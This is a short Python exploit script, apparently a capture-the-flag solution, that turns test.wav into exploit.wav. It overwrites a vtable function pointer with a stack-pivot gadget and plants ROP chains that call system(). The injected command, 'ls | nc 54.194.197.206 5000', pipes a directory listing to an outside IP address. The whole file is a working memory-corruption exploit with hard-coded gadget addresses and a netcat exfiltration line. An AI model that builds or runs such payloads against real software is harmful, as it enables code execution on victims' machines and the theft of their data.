#!/usr/bin/env python3

import struct

with open('test.wav', 'rb') as fin:
    wav_data = fin.read()

SAMPLES_START = 0x2C
VTABLE_OFFSET = 224
VTABLE_ENTRY_OFFSET = 8

FRAME_BUFFER = 0x00000000004d4c20

GADGET_PIVOT = 0x00402db0

ROP2 = [
    #0x00401a93,
    0x004a116a, # pop rdi, ret
    FRAME_BUFFER + 1000,
    0x4a32a4,
    0x402864, # jmp system()
    #0x401b49, # call system()
]

ROP1 = [
    0x0049b2df,
]

fptr_offset = SAMPLES_START+VTABLE_OFFSET+VTABLE_ENTRY_OFFSET
rop1_offset = SAMPLES_START
rop2_offset = SAMPLES_START + 64
wav_data_new = wav_data
wav_data_new = wav_data_new[:fptr_offset] + struct.pack('<Q', GADGET_PIVOT) + wav_data_new[fptr_offset+8:]
wav_data_new = wav_data_new[:rop1_offset] + struct.pack('<%dQ' % len(ROP1), *ROP1) + wav_data_new[rop1_offset+8*len(ROP1):]
wav_data_new = wav_data_new[:rop2_offset] + struct.pack('<%dQ' % len(ROP2), *ROP2) + wav_data_new[rop2_offset+8*len(ROP2):]

cmd = b'ls   | nc 54.194.197.206 5000\0'
wav_data_new = wav_data_new[:SAMPLES_START+1000] + cmd + wav_data_new[SAMPLES_START+1000+len(cmd):]

assert len(wav_data_new) == len(wav_data)

with open('exploit.wav', 'wb') as fout:
    fout.write(wav_data_new)
